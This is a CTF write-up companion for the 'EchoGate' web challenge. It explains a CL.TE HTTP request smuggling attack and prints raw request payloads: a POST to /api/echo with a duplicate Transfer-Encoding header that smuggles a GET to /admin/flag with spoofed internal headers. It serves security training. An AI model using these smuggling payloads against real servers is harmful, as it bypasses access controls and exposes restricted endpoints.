# EchoGate — HTTP Request Smuggling (CL.TE)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0F30CDD760CFEC98`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: web/echogate.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/echogate.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Le service expose un endpoint /api/echo qui renvoie le contenu envoyé dans le body. Un endpoint /admin/flag existe mais n'est accessible qu'aux requêtes internes (vérification de headers comme X-Internal-Request ou X-Forwarded-For). L'objectif est d'accéder à /admin/flag sans avoir d'accès direct, en exploitant une désynchronisation entre le front-end et le back-end sur l'interprétation de la longueur du corps HTTP.

## Concept

Le service expose un endpoint /api/echo qui renvoie le contenu envoyé dans le body. Un endpoint /admin/flag existe mais n'est accessible qu'aux requêtes internes (vérification de headers comme X-Internal-Request ou X-Forwarded-For). L'objectif est d'accéder à /admin/flag sans avoir d'accès direct, en exploitant une désynchronisation entre le front-end et le back-end sur l'interprétation de la longueur du corps HTTP.

## Objective

Reproduce the documented solution for EchoGate — HTTP Request Smuggling (CL.TE) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Construction de la requête smugglée
- 2. Enveloppe CL.TE
- Flag

## Tools

python

## Phases

### analysis: 1. Construction de la requête smugglée

La requête smugglée cible /admin/flag avec les headers nécessaires pour se faire passer pour une requête interne :

Documented artifact:
GET /admin/flag HTTP/1.1
Host: :
X-Internal-Request: true
X-Forwarded-For: 127.0.0.1
Connection: close

### analysis: 2. Enveloppe CL.TE

La requête principale est un POST vers /api/echo avec un double Transfer-Encoding : Content-Length couvre tout le body (chunks + requête smugglée). Le back-end s'arrête au chunk 0, traite le POST, puis parse le reste comme une nouvelle requête GET vers /admin/flag.

Documented artifact:
POST /api/echo HTTP/1.1
Host: :
Transfer-Encoding: chunked
Transfer-Encoding: x
Content-Length: 
Connection: close

5\r\n
hello\r\n
0\r\n
\r\n
GET /admin/flag HTTP/1.1\r\n
Host: :\r\n
X-Internal-Request: true\r\n
X-Forwarded-For: 127.0.0.1\r\n
Connection: close\r\n
\r\n

### flag_recovery: Flag

Write-up par k1lls3vr4q — BUG|PWN CTF · EchoGate.*

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `web/echogate.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/echogate.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
